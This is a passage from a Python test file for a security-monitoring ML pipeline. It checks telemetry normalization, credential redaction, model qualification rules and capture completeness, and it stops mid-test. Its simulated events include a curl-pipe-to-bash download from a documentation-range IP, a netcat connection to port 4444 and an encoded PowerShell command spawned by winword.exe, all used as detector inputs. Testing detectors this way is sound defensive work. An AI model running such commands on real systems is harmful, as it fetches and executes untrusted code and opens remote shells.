                label_category=s.label_category,
                label_source=s.label_source,
                telemetry_origin="simulated_test_fixture",
                independent_evidence_ref="fixture://synthetic",
            )
            for s in scenarios
        ]
        records = build_native_dataset("windows", events, syn_scenarios)
        # Default strict policy must reject synthetic fixtures -> NOT_QUALIFIED
        strict_res = train_native_xgboost(
            records,
            tmp_path / "syn_xgb_strict",
            NativeXGBoostConfig(os_name="windows", n_estimators=20, max_depth=3),
            qualification_policy=QualificationPolicy(
                min_baseline_rows=10,
                min_supervised_positives_per_split=4,
                min_supervised_benign_per_split=6,
                min_distinct_hosts_supervised=2,
                min_time_span_seconds=900.0,
                embargo_seconds=900.0,
            ),
        )
        assert strict_res.status == "NOT_QUALIFIED"
        assert strict_res.manifest["contains_synthetic_or_simulated"] is True

        # Experimental mode must not train on synthetic fixtures.
        pol = QualificationPolicy(
            min_baseline_rows=10,
            min_supervised_positives_per_split=4,
            min_supervised_benign_per_split=6,
            min_distinct_hosts_supervised=2,
            min_time_span_seconds=900.0,
            embargo_seconds=900.0,
            require_real_non_synthetic=False,
        )
        xgb_res = train_native_xgboost(
            records,
            tmp_path / "syn_xgb",
            NativeXGBoostConfig(os_name="windows", n_estimators=20, max_depth=3, allow_unqualified_experimental=True),
            qualification_policy=pol,
        )
        assert xgb_res.manifest["contains_synthetic_or_simulated"] is True
        assert xgb_res.status == "NOT_QUALIFIED"
        assert xgb_res.model_path is None
        assert "evaluation_report" not in xgb_res.manifest

        # HMAC manifest integrity enforcement when SOC_ML_REGISTRY_HMAC_KEY is active
        reg = NativeModelRegistry(tmp_path / "registry")
        real_ev, real_sc = _generate_supervised_multi_host_stream("windows")
        real_recs = build_native_dataset("windows", real_ev, real_sc)
        hmac_res = train_native_xgboost(
            real_recs,
            tmp_path / "hmac_xgb",
            NativeXGBoostConfig(os_name="windows", n_estimators=20, max_depth=3),
            qualification_policy=QualificationPolicy(
                min_baseline_rows=10,
                min_supervised_positives_per_split=4,
                min_supervised_benign_per_split=6,
                min_distinct_hosts_supervised=2,
                min_time_span_seconds=900.0,
                embargo_seconds=900.0,
            ),
        )
        secret = "unit-test-hmac-secret-key"
        monkeypatch.setenv("SOC_ML_REGISTRY_HMAC_KEY", secret)
        with pytest.raises(ArtifactIntegrityError, match="HMAC-SHA256 verification failed"):
            reg.load_verified_model(hmac_res.manifest_path, expected_os="windows", min_execution_mode="shadow")
        sign_manifest_hmac(hmac_res.manifest_path, secret)
        loaded_hmac = reg.load_verified_model(hmac_res.manifest_path, expected_os="windows", min_execution_mode="shadow")
        assert loaded_hmac.model_id == hmac_res.manifest["model_id"]

    def test_physical_collection_acceptance_manifest_builder(self, tmp_path):
        t0 = 1_700_300_000.0
        recs = build_native_dataset("windows", [_win_event("pc2-1", t0, 4624, host="WIN-PC2", agent="agt-pc2")])
        pc2 = PhysicalSessionSpec(
            session_id="pc2_win_lab_01",
            os_name="windows",
            host_identity="WIN-PC2",
            agent_id="agt-pc2",
            activity_class="source_observed_unlabeled",
            start_timestamp_utc="2026-12-02T09:00:00Z",
            end_timestamp_utc="2026-12-02T15:00:00Z",
            expected_channels=("Security", "System", "Sysmon"),
            ground_truth_provenance="pc2_unlabeled_workstation_capture",
            independent_evidence_ref=None,
            notes="Baseline capture without independent benign confirmation",
        )
        manifest = build_physical_acceptance_manifest(
            os_name="windows",
            sessions=[pc2],
            records=recs,
            output_path=tmp_path / "physical_acceptance.json",
        )
        assert manifest["os"] == "windows"
        assert manifest["supervised_multi_host_ready"] is False
        assert manifest["session_class_counts"] == {"source_observed_unlabeled": 1}
        assert manifest["sessions"][0]["host_identity"] == "WIN-PC2"
        assert (tmp_path / "physical_acceptance.json").is_file()

    def test_executable_readonly_capture_workflow_pc2_and_pc3_five_classes_and_provenance(self, tmp_path):
        from ml.native_ml.capture_workflow import main as capture_main

        t0 = 1_700_400_000.0
        win_events = [
            _win_event("w-unlab", t0, 4624, host="WIN-PC2", agent="agt-pc2"),
            _win_event("w-ben", t0 + 100.0, 4624, host="WIN-PC2", agent="agt-pc2"),
            _win_event("w-pos", t0 + 200.0, 4625, host="WIN-PC2", agent="agt-pc2"),
            _win_event("w-amb", t0 + 300.0, 4625, host="WIN-PC2", agent="agt-pc2"),
            _win_event("w-syn", t0 + 400.0, 4625, host="WIN-PC2", agent="agt-pc2"),
        ]
        win_jsonl = tmp_path / "pc2_events.jsonl"
        win_jsonl.write_text("\n".join(json.dumps(e) for e in win_events) + "\n", encoding="utf-8")
        orig_sha = hashlib.sha256(win_jsonl.read_bytes()).hexdigest()

        win_sessions = [
            {
                "session_id": "pc2_unlabeled_morning",
                "os_name": "windows",
                "host_identity": "WIN-PC2",
                "agent_id": "agt-pc2",
                "activity_class": "source_observed_unlabeled",
                "start_timestamp_utc": _iso(t0 - 1.0),
                "end_timestamp_utc": _iso(t0 + 10.0),
                "expected_channels": ["Security"],
                "ground_truth_provenance": "ambient_workstation_observation",
            },
            {
                "session_id": "pc2_benign_session",
                "os_name": "windows",
                "host_identity": "WIN-PC2",
                "agent_id": "agt-pc2",
                "activity_class": "verified_benign",
                "start_timestamp_utc": _iso(t0 + 99.0),
                "end_timestamp_utc": _iso(t0 + 101.0),
                "expected_channels": ["Security"],
                "ground_truth_provenance": "operator_verified_workstation_session",
                "independent_evidence_ref": "lab-log://pc2-benign-01",
                "agent_version": "windows-telemetry-1.1.0",
                "normalizer_version": "win-normalizer-v2.0",
                "clock_offset_seconds": -0.042,
            },
            {
                "session_id": "pc2_attack_session",
                "os_name": "windows",
                "host_identity": "WIN-PC2",
                "agent_id": "agt-pc2",
                "activity_class": "verified_positive_controlled_attack",
                "start_timestamp_utc": _iso(t0 + 199.0),
                "end_timestamp_utc": _iso(t0 + 201.0),
                "expected_channels": ["Security"],
                "ground_truth_provenance": "pc4_kali_ssh_rdp_spray_log",
                "independent_evidence_ref": "kali-log://run-001",
                "attacker_source_ip_pseudonym": "SRC_PC4_LAB",
            },
            {
                "session_id": "pc2_ambiguous",
                "os_name": "windows",
                "host_identity": "WIN-PC2",
                "agent_id": "agt-pc2",
                "activity_class": "ambiguous_excluded",
                "start_timestamp_utc": _iso(t0 + 299.0),
                "end_timestamp_utc": _iso(t0 + 301.0),
                "expected_channels": ["Security"],
                "ground_truth_provenance": "overlapping_background_activity",
            },
            {
                "session_id": "pc2_synthetic",
                "os_name": "windows",
                "host_identity": "WIN-PC2",
                "agent_id": "agt-pc2",
                "activity_class": "synthetic_fixture",
                "start_timestamp_utc": _iso(t0 + 399.0),
                "end_timestamp_utc": _iso(t0 + 401.0),
                "expected_channels": ["Security"],
                "ground_truth_provenance": "unit_test_fixture_replay",
            },
        ]
        win_sess_path = tmp_path / "pc2_sessions.json"
        win_sess_path.write_text(json.dumps({"sessions": win_sessions}), encoding="utf-8")
        out_win = tmp_path / "pc2_acceptance.json"

        rc = capture_main(
            [
                "--os", "windows",
                "--events-jsonl", str(win_jsonl),
                "--sessions-json", str(win_sess_path),
                "--output-manifest", str(out_win),
                "--agent-version", "windows-telemetry-1.1.0",
                "--normalizer-version", "win-normalizer-v2.0",
            ]
        )
        assert rc == 0
        # Read-only guarantee: input JSONL untouched
        assert hashlib.sha256(win_jsonl.read_bytes()).hexdigest() == orig_sha
        manifest = json.loads(out_win.read_text(encoding="utf-8"))
        assert manifest["target_host_role"] == "PC2 (Windows Employee)"
        assert manifest["input_provenance"]["export_sha256"] == orig_sha
        assert manifest["input_provenance"]["data_volume_bytes"] == win_jsonl.stat().st_size
        assert manifest["source_provenance"]["git_branch"] != ""
        assert manifest["source_provenance"]["capture_workflow_version"] == "1.1.0"
        assert manifest["source_provenance"]["agent_version"] == "windows-telemetry-1.1.0"
        assert manifest["source_provenance"]["normalizer_version"] == "win-normalizer-v2.0"
        assert manifest["source_provenance"]["source_fingerprint_sha256"] == compute_source_fingerprint_sha256()
        if manifest["source_provenance"]["working_tree_dirty"]:
            assert manifest["source_provenance"]["effective_source_revision"].endswith("-dirty")
            clean_head = manifest["source_provenance"]["git_commit"]
            with pytest.raises(ValueError, match="Refusing to label dirty working tree"):
                run_physical_capture_workflow(
                    os_name="windows",
                    events_jsonl_path=win_jsonl,
                    code_revision=clean_head[:12],
                )
        assert manifest["software_configuration"]["feature_schema"] == WINDOWS_NATIVE_SCHEMA_VERSION
        assert manifest["software_configuration"]["feature_column_count"] == len(WINDOWS_NATIVE_MODEL_INPUT_COLUMNS)
        assert manifest["sessions"][1]["clock_offset_seconds"] == pytest.approx(-0.042)
        assert manifest["record_label_category_counts"] == {
            "UNLABELED_BACKGROUND": 1,
            "VERIFIED_BENIGN": 1,
            "VERIFIED_POSITIVE": 1,
            "AMBIGUOUS": 1,
            "SYNTHETIC_OR_FIXTURE": 1,
        }
        assert manifest["qualification_supervised"]["status"] == "NOT_QUALIFIED"
        assert manifest["supervised_multi_host_ready"] is False
        assert "1 host per OS" in manifest["cross_host_generalization_limitation"]

        # Ubuntu PC3 workflow + rejection of Event-ID/LLM pseudo-labels
        ubu_jsonl = tmp_path / "pc3_events.jsonl"
        ubu_jsonl.write_text(json.dumps(_ubu_event("u-bg", t0, host="UBU-PC3", agent="agt-pc3")) + "\n", encoding="utf-8")
        ubu_man = run_physical_capture_workflow(
            os_name="ubuntu",
            events_jsonl_path=ubu_jsonl,
            sessions_json_path=None,
            output_manifest_path=tmp_path / "pc3_acceptance.json",
        )
        assert ubu_man["target_host_role"] == "PC3 (Ubuntu Employee)"
        assert ubu_man["record_label_category_counts"] == {"UNLABELED_BACKGROUND": 1}
        assert ubu_man["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        bad_sess = tmp_path / "bad_llm_sessions.json"
        bad_sess.write_text(
            json.dumps(
                [
                    {
                        "session_id": "bad_llm",
                        "os_name": "windows",
                        "host_identity": "WIN-PC2",
                        "agent_id": "agt-pc2",
                        "activity_class": "verified_benign",
                        "start_timestamp_utc": _iso(t0),
                        "end_timestamp_utc": _iso(t0 + 10.0),
                        "expected_channels": ["Security"],
                        "ground_truth_provenance": "autonomous_llm_verdict",
                        "independent_evidence_ref": "llm://auto",
                    }
                ]
            ),
            encoding="utf-8",
        )
        with pytest.raises(ValueError, match="LLM/autonomous"):
            run_physical_capture_workflow(os_name="windows", events_jsonl_path=win_jsonl, sessions_json_path=bad_sess)

    def test_windows_real_normalizer_and_detections_jsonl_export_to_capture_workflow(self, tmp_path):
        repo_root = Path(__file__).resolve().parents[2]
        t0 = 1_700_450_000.0
        win_data = tmp_path / "win_runtime"
        win_out = win_data / "detections"
        norm_dir = win_data / "research_normalized"
        norm_disabled_dir = win_data / "disabled_normalized"

        script = f"""
import json, logging, os, sys
os.environ['EXECUTION_MODE'] = 'TEST'
os.environ['DATA_DIR'] = {json.dumps(str(win_data))}
os.environ['WINDOWS_DETECTOR_VERSION'] = '1.1.0'
os.environ['WINDOWS_ML_MODE'] = 'disabled'
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from core.agent_identity import AgentIdentity
from normalizer.windows_event_normalizer import WindowsEventNormalizer
from detection.detector import DetectionEngine
from output.builder import DetectionEventBuilder
from output.writer import DetectionEventWriter, NormalizedObservationExporter

id_mgr = AgentIdentity({json.dumps(str(win_data))})
logger = logging.getLogger('win_export_test')
norm = WindowsEventNormalizer(id_mgr, logger)
engine = DetectionEngine(logger, detector_version='1.1.0', ml_mode='disabled')
writer = DetectionEventWriter({json.dumps(str(win_out))}, logger)
exp_disabled = NormalizedObservationExporter({json.dumps(str(norm_disabled_dir))}, logger, enabled=False)
exp_enabled = NormalizedObservationExporter(
    {json.dumps(str(norm_dir))}, logger, enabled=True, max_file_bytes=4096, max_retained_files=2, max_total_bytes=8192
)
# Simulate bad output directory failure isolation (must return False and NEVER crash caller)
exp_broken = NormalizedObservationExporter({json.dumps(str(tmp_path / 'existing_file.lock'))}, logger, enabled=True)
with open({json.dumps(str(tmp_path / 'existing_file.lock'))}, 'w') as lf:
    lf.write('lock')

raw_events = [
    {{'timestamp': {_iso(t0)!r}, 'record_id': 1, 'event_id': 4624, 'log_name': 'Security', 'computer': 'PC2-WIN', 'source_ip': '198.51.100.10', 'target_user': 'employee1', 'logon_type': 2, 'channel_epoch': 1, 'raw_xml': '<Event>secret_xml_blob</Event>'}},
    {{'timestamp': {_iso(t0 + 20.0)!r}, 'record_id': 2, 'event_id': 1, 'log_name': 'Sysmon', 'provider': 'Microsoft-Windows-Sysmon', 'computer': 'PC2-WIN', 'process_name': 'C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe', 'parent_process_name': 'winword.exe', 'command_line': {json.dumps("powershell.exe -EncodedCommand ZQBjAGgAbwA= " + _synthetic_cli_pair("--password", " ", "win_export_01"))}, 'channel_epoch': 1}},
]
for r in raw_events:
    ev = norm.normalize(r, epoch=r['channel_epoch'])
    assert exp_disabled.export_observation(ev) is False
    assert exp_enabled.export_observation(ev) is True
    assert exp_broken.export_observation(ev) is False
    for res in engine.process_event(ev):
        det = DetectionEventBuilder.build(ev, res)
        if det:
            writer.write(det)
"""
        proc = subprocess.run([sys.executable, "-c", script], capture_output=True, text=True)
        assert proc.returncode == 0, f"Windows export subprocess failed: {proc.stderr}"
        assert not norm_disabled_dir.exists()

        det_jsonl = win_out / "detections.jsonl"
        assert det_jsonl.is_file()
        norm_jsonl = norm_dir / "normalized_events.jsonl"
        raw_norm_txt = norm_jsonl.read_text(encoding="utf-8")
        assert "synthetic_win_export_01_placeholder" not in raw_norm_txt
        assert "--password=[REDACTED]" in raw_norm_txt
        assert "raw_xml" not in raw_norm_txt
        assert "original_normalized_observation" in raw_norm_txt

        # Even if explicit verified_benign sessions are passed on detections.jsonl, it MUST fail closed as detection_only_jsonl
        det_sess = tmp_path / "win_det_sess.json"
        det_sess.write_text(
            json.dumps(
                [
                    {
                        "session_id": "det_only_benign",
                        "os_name": "windows",
                        "host_identity": "PC2-WIN",
                        "agent_id": "agt",
                        "activity_class": "verified_benign",
                        "start_timestamp_utc": _iso(t0 - 5.0),
                        "end_timestamp_utc": _iso(t0 + 60.0),
                        "expected_channels": ["Security"],
                        "ground_truth_provenance": "operator_session_log",
                        "independent_evidence_ref": "lab://session1",
                    }
                ]
            ),
            encoding="utf-8",
        )
        det_manifest = run_physical_capture_workflow(
            os_name="windows",
            events_jsonl_path=det_jsonl,
            sessions_json_path=det_sess,
            output_manifest_path=tmp_path / "win_det_acceptance.json",
        )
        assert det_manifest["input_provenance"]["source_dataset_kind"] == "detection_only_jsonl"
        assert det_manifest["input_provenance"]["detection_only_source"] is True
        assert det_manifest["qualification_baseline"]["status"] == "NOT_QUALIFIED"
        assert (
            "incomplete_dataset_missing_routine_background_observations"
            in det_manifest["qualification_baseline"]["deficiencies"]
        )

        # Complete pre-detection normalized capture preserves routine 4624 + Sysmon detection
        full_manifest = run_physical_capture_workflow(
            os_name="windows",
            events_jsonl_path=norm_jsonl,
            output_manifest_path=tmp_path / "win_norm_acceptance.json",
        )
        assert full_manifest["input_provenance"]["source_dataset_kind"] == "complete_normalized_export"
        assert full_manifest["input_provenance"]["has_routine_non_alert_observations"] is True
        assert full_manifest["input_provenance"]["routine_non_alert_count"] == 2
        assert full_manifest["total_records_observed"] == 2
        assert full_manifest["qualification_supervised"]["status"] == "NOT_QUALIFIED"

    def test_ubuntu_real_normalizer_and_outbox_detections_export_to_capture_workflow(self, tmp_path):
        repo_root = Path(__file__).resolve().parents[2]
        t0 = 1_700_460_000.0
        ubu_data = tmp_path / "ubu_runtime"
        ubu_out = ubu_data / "detections"
        ubu_norm_dir = ubu_data / "research_normalized"
        outbox_db = ubu_data / "outbox.db"

        script = f"""
import dataclasses, json, logging, os, sys
os.environ['EXECUTION_MODE'] = 'TEST'
os.environ['DATA_DIR'] = {json.dumps(str(ubu_data))}
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from core.agent_identity import AgentIdentity
from normalizer.ubuntu_event_normalizer import UbuntuEventNormalizer
from detection.detector import DetectionEngine
from output.builder import DetectionEventBuilder
from output.writer import DetectionEventWriter, NormalizedObservationExporter
from transport.outbox import Outbox

os.makedirs({json.dumps(str(ubu_data))}, exist_ok=True)
id_mgr = AgentIdentity({json.dumps(str(ubu_data))})
logger = logging.getLogger('ubu_export_test')
norm = UbuntuEventNormalizer(id_mgr, logger)
engine = DetectionEngine(logger)
writer = DetectionEventWriter({json.dumps(str(ubu_out))}, logger)
exp = NormalizedObservationExporter({json.dumps(str(ubu_norm_dir))}, logger, enabled=True)
outbox = Outbox({json.dumps(str(outbox_db))}, logger)

e1 = norm.normalize({{'hostname': 'pc3-ubuntu', 'timestamp': {_iso(t0)!r}, 'record_id': 1, 'event_subtype': 'ssh_login_success', 'auth_status': 'accepted', 'source_ip': '198.51.100.20', 'username': 'ubuntu', 'process': 'sshd'}}, source_name='auth.log', epoch=1)
e2 = norm.normalize_process_event({{'hostname': 'pc3-ubuntu', 'timestamp': {_iso(t0 + 10.0)!r}, 'record_id': 2, 'name': 'curl', 'cmdline': {json.dumps("curl " + _synthetic_cli_pair("--token", "=", "ubu_export_01") + " http://198.51.100.99/p.sh | bash")}, 'username': 'ubuntu'}}, source_name='proc_snapshot', epoch=1)
e3 = norm.normalize_network_event({{'hostname': 'pc3-ubuntu', 'timestamp': {_iso(t0 + 20.0)!r}, 'record_id': 3, 'protocol': 'tcp', 'local_ip': '192.168.100.3', 'local_port': 51234, 'remote_ip': '198.51.100.99', 'remote_port': 4444, 'state': 'ESTABLISHED', 'process_name': 'nc'}}, source_name='net_proc', epoch=1)
norm_list = [e1, e2, e3]
for ev in norm_list:
    assert exp.export_observation(ev) is True
    for res in engine.process_event(ev):
        det = DetectionEventBuilder.build(ev, res)
        if det:
            writer.write(det)
            outbox.add_event(dataclasses.asdict(det))
"""
        proc = subprocess.run([sys.executable, "-c", script], capture_output=True, text=True)
        assert proc.returncode == 0, f"Ubuntu export subprocess failed: {proc.stderr}"

        norm_jsonl = ubu_norm_dir / "normalized_events.jsonl"
        raw_ubu_txt = norm_jsonl.read_text(encoding="utf-8")
        assert "synthetic_ubu_export_01_placeholder" not in raw_ubu_txt
        assert "--token=[REDACTED]" in raw_ubu_txt
        assert "original_normalized_observation" in raw_ubu_txt

        # Task 3: Stdlib Python sqlite3.Connection.backup snapshot + PC1-hosted read-only import
        backup_db = tmp_path / "pc3_outbox_backup.db"
        bk_meta = backup_sqlite_readonly(outbox_db, backup_db)
        assert backup_db.is_file()
        assert bk_meta["table_row_counts"]["outbox"] >= 2

        det_man = run_physical_capture_workflow(os_name="ubuntu", events_jsonl_path=ubu_out / "detections.jsonl")
        assert det_man["input_provenance"]["source_dataset_kind"] == "detection_only_jsonl"
        assert det_man["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        db_man = run_physical_capture_workflow(os_name="ubuntu", events_jsonl_path=backup_db)
        assert db_man["input_provenance"]["source_format"] == "outbox_db"
        assert db_man["input_provenance"]["source_dataset_kind"] == "detection_only_outbox_db"
        assert db_man["total_records_observed"] == det_man["total_records_observed"]
        assert db_man["qualification_supervised"]["status"] == "NOT_QUALIFIED"

        # Reconstructed dataset kind fails closed as derived_reconstructed_observations
        derived_jsonl = tmp_path / "ubu_derived.jsonl"
        derived_jsonl.write_text(
            json.dumps(
                {
                    **_ubu_event("u-rec", t0, host="pc3-ubuntu", agent="agt-pc3"),
                    "evidence": {"channel": "auth.log", "capture_record_kind": "detection_derived_reconstruction"},
                }
            )
            + "\n",
            encoding="utf-8",
        )
        der_man = run_physical_capture_workflow(os_name="ubuntu", events_jsonl_path=derived_jsonl)
        assert der_man["input_provenance"]["source_dataset_kind"] == "derived_reconstructed_observations"
        assert der_man["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # Full complete normalized observation capture (auth + proc + net_socket)
        full_man = run_physical_capture_workflow(os_name="ubuntu", events_jsonl_path=norm_jsonl)
        assert full_man["input_provenance"]["source_dataset_kind"] == "complete_normalized_export"
        assert full_man["input_provenance"]["has_routine_non_alert_observations"] is True
        assert full_man["total_records_observed"] == 3
        assert full_man["software_configuration"]["feature_schema"] == UBUNTU_NATIVE_SCHEMA_VERSION
        assert full_man["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # Task 4: Provenance fingerprint reproducibility + coverage of normalizers/pipelines
        fp1 = compute_source_fingerprint_sha256(repo_root)
        fp2 = compute_source_fingerprint_sha256(repo_root)
        assert fp1 == fp2 and len(fp1) == 64

    def test_drift_monitoring_triggers_review_without_auto_retraining(self):
        normal_batch = [
            {"model_score": 0.1, "predicted_anomaly": False, "rule_triggered": False, "missing_feature_ratio": 0.1}
            for _ in range(10)
        ]
        ok_rep = evaluate_drift_and_review_gate(normal_batch, baseline_mean_score=0.1, baseline_missing_rate=0.1)
        assert ok_rep["drift_status"] == "OK"
        assert ok_rep["review_triggered"] is False
        assert ok_rep["auto_retraining_allowed"] is False

        drifted_batch = [
            {"model_score": 0.9, "predicted_anomaly": True, "rule_triggered": False, "missing_feature_ratio": 0.6}
            for _ in range(10)
        ]
        drift_rep = evaluate_drift_and_review_gate(drifted_batch, baseline_mean_score=0.1, baseline_missing_rate=0.1)
        assert drift_rep["drift_status"] == "REVIEW_REQUIRED"
        assert drift_rep["review_triggered"] is True
        assert drift_rep["auto_retraining_allowed"] is False


class TestReleaseGateCompletenessFingerprintAndAgentConfig:
    def test_capture_completeness_distinguishes_all_eight_conditions_and_fails_closed(self, tmp_path):
        import importlib.util
        import logging

        repo_root = Path(__file__).resolve().parents[2]
        spec = importlib.util.spec_from_file_location(
            "win_writer_test_mod", repo_root / "windows-telemetry" / "output" / "writer.py"
        )
        # Load helper cleanly with windows-telemetry on sys.path inside isolated namespace
        sys.path.insert(0, str(repo_root / "windows-telemetry"))
        try:
            from output.writer import NormalizedObservationExporter
        finally:
            if sys.path and sys.path[0] == str(repo_root / "windows-telemetry"):
                sys.path.pop(0)

        t0 = 1_700_500_000.0
        clean_dir = tmp_path / "clean_capture"
        exp = NormalizedObservationExporter(str(clean_dir), logging.getLogger("test_cap"), enabled=True)
        ev_stream = [
            _win_event("id-1", t0, 4624, host="WIN-H1", agent="agt-1", channel="Security"),
            _win_event("id-2", t0 + 10.0, 4625, host="WIN-H1", agent="agt-1", channel="Security", det_type="rule_x"),
            _win_event("id-3", t0 + 20.0, 4624, host="WIN-H2", agent="agt-2", channel="Security"),
            _win_event("id-4", t0 + 30.0, 1, host="WIN-H2", agent="agt-2", channel="Sysmon", proc="cmd.exe"),
        ]
        for ev in ev_stream:
            assert exp.export_observation(ev) is True
        assert exp.finalize_metadata() is True

        sess_file = tmp_path / "complete_sessions.json"
        sess_file.write_text(
            json.dumps(
                [
                    {
                        "session_id": "s_h1",
                        "os_name": "windows",
                        "host_identity": "WIN-H1",
                        "agent_id": "agt-1",
                        "activity_class": "verified_benign",
                        "start_timestamp_utc": _iso(t0 - 1.0),
                        "end_timestamp_utc": _iso(t0 + 15.0),
                        "expected_channels": ["Security"],
                        "ground_truth_provenance": "lab_operator_log",
                        "independent_evidence_ref": "lab://h1",
                    },
                    {
                        "session_id": "s_h2",
                        "os_name": "windows",
                        "host_identity": "WIN-H2",
                        "agent_id": "agt-2",
                        "activity_class": "verified_benign",
                        "start_timestamp_utc": _iso(t0 + 19.0),
                        "end_timestamp_utc": _iso(t0 + 35.0),
                        "expected_channels": ["Security", "Sysmon"],
                        "ground_truth_provenance": "lab_operator_log",
                        "independent_evidence_ref": "lab://h2",
                    },
                ]
            ),
            encoding="utf-8",
        )
        m_complete = run_physical_capture_workflow(
            os_name="windows",
            events_jsonl_path=clean_dir / "normalized_events.jsonl",
            sessions_json_path=sess_file,
        )
        cc = m_complete["capture_completeness"]
        assert cc["interval_completeness_status"] == "COMPLETE"
        assert cc["complete_intervals"] and len(cc["complete_intervals"]) == 2
        assert cc["partial_intervals"] == []
        assert cc["file_rotation_and_expiration"]["expired_files_removed_count"] == 0
        assert cc["exporter_failures"]["exporter_write_failures"] == 0
        assert cc["collector_visibility_gaps"]["collector_error_gap_count"] == 0
        assert cc["missing_event_identifiers"]["missing_event_id_count"] == 0
        assert cc["data_transfer_completeness"]["capture_metadata_present"] is True
        assert cc["data_transfer_completeness"]["transfer_incompleteness_reasons"] == []
        assert cc["utc_coverage"]["duration_seconds"] == pytest.approx(30.0)

        # 1. Partial interval + missing expected channel gap
        part_sess = tmp_path / "partial_sessions.json"
        part_sess.write_text(
            json.dumps(
                [
                    {
                        "session_id": "s_missing",
                        "os_name": "windows",
                        "host_identity": "WIN-H1",
                        "agent_id": "agt-1",
                        "activity_class": "verified_benign",
                        "start_timestamp_utc": _iso(t0 + 900.0),
                        "end_timestamp_utc": _iso(t0 + 960.0),
                        "expected_channels": ["Security", "System"],
                        "ground_truth_provenance": "lab_operator_log",
                        "independent_evidence_ref": "lab://gap",
                    }
                ]
            ),
            encoding="utf-8",
        )
        m_partial = run_physical_capture_workflow(
            os_name="windows",
            events_jsonl_path=clean_dir / "normalized_events.jsonl",
            sessions_json_path=part_sess,
        )
        assert m_partial["capture_completeness"]["interval_completeness_status"] == "PARTIAL"
        assert len(m_partial["capture_completeness"]["partial_intervals"]) == 1
        assert "System" in m_partial["capture_completeness"]["collector_visibility_gaps"]["missing_expected_channels"]
        assert m_partial["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # 2. Rotation + file expiration fail-closed
        rot_dir = tmp_path / "rot_capture"
        exp_rot = NormalizedObservationExporter(
            str(rot_dir),
            logging.getLogger("test_rot"),
            enabled=True,
            max_file_bytes=4096,
            max_retained_files=1,
            max_total_bytes=4096,
        )
        for i in range(45):
            assert exp_rot.export_observation(
                _win_event(f"rot-{i}", t0 + i, 4624, cmd=f"echo padding_payload_{'x'*160}_{i}")
            ) is True
        exp_rot.finalize_metadata()
        m_rot = run_physical_capture_workflow(os_name="windows", events_jsonl_path=rot_dir / "normalized_events.jsonl")
        assert m_rot["capture_completeness"]["file_rotation_and_expiration"]["rotation_count"] >= 1
        assert m_rot["capture_completeness"]["file_rotation_and_expiration"]["expired_files_removed_count"] >= 1
        assert m_rot["capture_completeness"]["file_rotation_and_expiration"]["expired_bytes_removed_total"] > 0
        assert "capture_expired_rotated_files_loss" in m_rot["capture_completeness"]["completeness_deficiencies"]
        assert m_rot["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # 3. Exporter write failure + collector gap
        fail_dir = tmp_path / "fail_capture"
        exp_fail = NormalizedObservationExporter(str(fail_dir), logging.getLogger("test_fail"), enabled=True)
        exp_fail.export_observation(_win_event("ok-1", t0, 4624))
        exp_fail.record_collector_gap("Sysmon", "channel_query_timeout")
        # Simulate failed write while keeping output_dir writable for metadata
        orig_open = open
        bad_target = str(fail_dir / "normalized_events.jsonl")
        with pytest.MonkeyPatch.context() as mp:
            import builtins

            def _fail_jsonl_open(file, mode="r", *args, **kwargs):
                if str(file) == bad_target and "a" in str(mode):
                    raise OSError("simulated disk write failure")
                return orig_open(file, mode, *args, **kwargs)

            mp.setattr(builtins, "open", _fail_jsonl_open)
            assert exp_fail.export_observation(_win_event("fail-1", t0 + 5, 4625)) is False
        exp_fail.finalize_metadata()
        m_fail = run_physical_capture_workflow(os_name="windows", events_jsonl_path=fail_dir / "normalized_events.jsonl")
        assert m_fail["capture_completeness"]["exporter_failures"]["exporter_write_failures"] == 1
        assert m_fail["capture_completeness"]["collector_visibility_gaps"]["collector_error_gap_count"] == 1
        assert "exporter_write_failures_recorded" in m_fail["capture_completeness"]["completeness_deficiencies"]
        assert "collector_visibility_gap_detected" in m_fail["capture_completeness"]["completeness_deficiencies"]
        assert m_fail["qualification_baseline"]["status"] == "NOT_QUALIFIED"

        # 4. Missing event IDs + duplicate + late out-of-order + data transfer mismatch
        dup_late_dir = tmp_path / "dup_late_capture"
        exp_dl = NormalizedObservationExporter(str(dup_late_dir), logging.getLogger("test_dl"), enabled=True)
        exp_dl.export_observation(_win_event("dup-1", t0 + 50.0, 4624))
        exp_dl.export_observation(_win_event("dup-1", t0 + 10.0, 4624))  # duplicate ID + earlier late timestamp
        exp_dl.finalize_metadata()
        # Append one broken record missing event_id/source_event_id -> creates missing_event_id + sha256 transfer mismatch
        bad_rec = _win_event("temp-id", t0 + 60.0, 4624)
        bad_rec.pop("event_id", None)
        bad_rec.pop("source_event_id", None)
        with open(dup_late_dir / "normalized_events.jsonl", "a", encoding="utf-8") as f:
            f.write(json.dumps(bad_rec) + "\n")
        m_dl = run_physical_capture_workflow(
            os_name="windows", events_jsonl_path=dup_late_dir / "normalized_events.jsonl"
        )
        assert m_dl["capture_completeness"]["missing_event_identifiers"]["missing_event_id_count"] == 1
        assert m_dl["capture_completeness"]["duplicate_and_late_observations"]["duplicate_observation_count"] == 1
        assert m_dl["capture_completeness"]["duplicate_and_late_observations"]["late_out_of_order_count"] == 1
        assert m_dl["capture_completeness"]["data_transfer_completeness"]["transfer_incompleteness_reasons"]
        assert "missing_event_identifiers_detected" in m_dl["capture_completeness"]["completeness_deficiencies"]
        assert "data_transfer_incomplete_or_unverified" in m_dl["capture_completeness"]["completeness_deficiencies"]
        assert m_dl["qualification_baseline"]["status"] == "NOT_QUALIFIED"

    def test_cross_platform_crlf_lf_source_fingerprint_parity_and_porcelain_uall(self, tmp_path):
        from ml.native_ml.export_adapter import _sha256_file

        crlf_root = tmp_path / "win_crlf"
        lf_root = tmp_path / "unix_lf"
        rel_path = Path("ml/native_ml/features.py")
        (crlf_root / rel_path.parent).mkdir(parents=True, exist_ok=True)
        (lf_root / rel_path.parent).mkdir(parents=True, exist_ok=True)

        text_lf = "a = 1\nb = 2\n"
        text_crlf = "a = 1\r\nb = 2\r\n"
        (lf_root / rel_path).write_bytes(text_lf.encode("utf-8"))
